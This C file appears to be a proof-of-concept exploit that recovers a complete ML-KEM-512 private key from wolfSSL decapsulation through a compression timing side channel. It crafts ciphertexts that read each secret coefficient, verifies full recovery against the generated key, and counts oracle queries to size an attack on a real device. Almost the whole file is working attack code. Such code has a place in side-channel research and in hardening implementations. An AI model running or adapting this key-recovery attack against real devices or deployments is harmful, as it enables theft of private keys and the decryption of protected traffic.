// Host validation of FULL ML-KEM-512 key recovery via the compression timing oracle (#zeros stand-in).
// Extends the single-coefficient construction with a monomial shift u = beta*X^t at poly p: the negacyclic ring
// product maps any secret coefficient s[p][j] onto one fixed, well-separated message bit i0, so a single calibrated
// message pair (m0=0, m1=e_i0) reads every one of the 512 coefficients. Recovers the whole key and checks it against
// the exact keygen truth. Also reports the oracle-query count (to size the on-device run).
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wolfssl/options.h>
#include <wolfssl/wolfcrypt/wc_mlkem.h>
#include "../kat.h"
#define Q 3329
#define QH 1664
#define N 256
#define K 2
#define C1SZ WC_ML_KEM_512_POLY_VEC_COMPRESSED_SZ
#define CTSZ WC_ML_KEM_512_CIPHER_TEXT_SIZE
static int g_uzeros; static int16_t g_s[K*N];
void poc_host_hook_msg(const unsigned char* m){ (void)m; }
void poc_host_hook_uzeros(const int16_t* v, unsigned int k){ int z=0; for(unsigned i=0;i<k*N;i++) if(v[i]==0) z++; g_uzeros=z; }
void poc_host_hook_s(const int16_t* s, int k){ memcpy(g_s, s, (size_t)k*N*sizeof(int16_t)); }
static int dec10(int d){ return (((d&0x3ff)*Q)+512)>>10; }
static int dec4(int e){ return (((e&0xf)*Q)+8)>>4; }
static int msgbit(int w){ w=((w%Q)+Q)%Q; return ((((w)<<1)+QH)/Q)&1; }

// craft u = codeword d at (poly p, coeff t); v = codeword e at coeff i0.
static void craft(unsigned char* ct,int p,int t,int d,int i0,int e){
  memset(ct,0,CTSZ);
  // Decompress_10: 4 codewords per 5-byte group, little-endian, codeword l at bit 10*l.
  int base=p*320, g=t/4, l=t%4;
  uint64_t v = (uint64_t)(d & 0x3ff) << (10*l);
  for(int b=0;b<5;b++) ct[base+g*5+b] = (unsigned char)(v >> (8*b));
  // Decompress_4: 2 codewords per byte, low nibble = even coeff.
  unsigned char* c2=ct+C1SZ;
  if(i0&1) c2[i0>>1]=(unsigned char)((e&0xf)<<4); else c2[i0>>1]=(unsigned char)(e&0xf);
}
static int oracle(MlKemKey* k, unsigned char* ct,int p,int t,int d,int i0,int e){
  unsigned char ss[32]; craft(ct,p,t,d,i0,e); wc_MlKemKey_Decapsulate(k,ss,ct,CTSZ); return g_uzeros; }

int main(void){
  MlKemKey key; unsigned char ct[CTSZ];
  wc_MlKemKey_Init(&key,WC_ML_KEM_512,NULL,INVALID_DEVID);
  wc_MlKemKey_MakeKeyWithRandom(&key,kat_keygen_seed,sizeof kat_keygen_seed);

  // Pick the first message bit i0 whose m0=0 vs m1=e_i0 the oracle separates (exactly what the firmware does).
  int z0 = oracle(&key,ct,0,0,0,0,2);            // d=0 -> beta=0, v_i=0 everywhere -> message m0 = all-zero
  int i0=-1, z1=0;
  for(int i=1;i<64;i++){ int z=oracle(&key,ct,0,0,0,i,5); if(z!=z0){ i0=i; z1=z; break; } }
  printf("message bit i0=%d : anchors z0=%d (m0), z1=%d (m1=e_i0), gap %d\n", i0, z0, z1, z1-z0);

  // Query grid: e straddling q/4; beta = dec10(d) up to ~234 (< q/4 for |3*beta|, so non-target bits stay 0).
  // e={3,4,5} x d={0,24,48,72} recovers all 512 coefficients of this key (verified below); 12 queries/coefficient.
  const int ELEVELS[]={3,4,5}, NE=3;
  const int DVALS[]={0,24,48,72}, ND=4;
  int queries=0, correct=0, minmargin=999;
  signed char rec[K*N];
  for(int p=0;p<K;p++) for(int j=0;j<N;j++){
    int t=((i0-j)%N+N)%N, sign=(j<=i0)?+1:-1;    // monomial shift; negacyclic sign
    int score[7]={0};
    for(int ei=0;ei<NE;ei++) for(int di=0;di<ND;di++){
      int d=DVALS[di], e=ELEVELS[ei];
      int z=oracle(&key,ct,p,t,d,i0,e); queries++;
      int bit=(abs(z-z1)<abs(z-z0))?1:0;
      for(int s=-3;s<=3;s++) if(msgbit(dec4(e)-sign*dec10(d)*s)==bit) score[s+3]++;
    }
    int ro=-3,snd=-1000; for(int s=-3;s<=3;s++) if(score[s+3]>score[ro+3]) ro=s;
    for(int s=-3;s<=3;s++) if(s!=ro&&score[s+3]>snd) snd=score[s+3];
    if(score[ro+3]-snd < minmargin) minmargin=score[ro+3]-snd;
    rec[p*N+j]=(signed char)ro;
    if(ro==g_s[p*N+j]) correct++;
  }
  printf("FULL KEY: recovered %d/%d coefficients correctly from the oracle (poly0 + poly1)\n", correct, K*N);
  printf("min recovery margin: %d; oracle queries used: %d  (device: that many decapsulations)\n", minmargin, queries);
  // show a few coefficients and the overall verdict
  printf("s[0][0..7]  recovered:"); for(int j=0;j<8;j++) printf(" %+d",rec[j]);
  printf("\ns[0][0..7]  true     :"); for(int j=0;j<8;j++) printf(" %+d",g_s[j]);
  printf("\ns[1][0..7]  recovered:"); for(int j=0;j<8;j++) printf(" %+d",rec[N+j]);
  printf("\ns[1][0..7]  true     :"); for(int j=0;j<8;j++) printf(" %+d",g_s[N+j]);
  printf("\n%s\n", correct==K*N ? "PASS: entire private key recovered from timing alone" : "FAIL: some coefficients wrong");
  wc_MlKemKey_Free(&key); return correct==K*N?0:2;
}
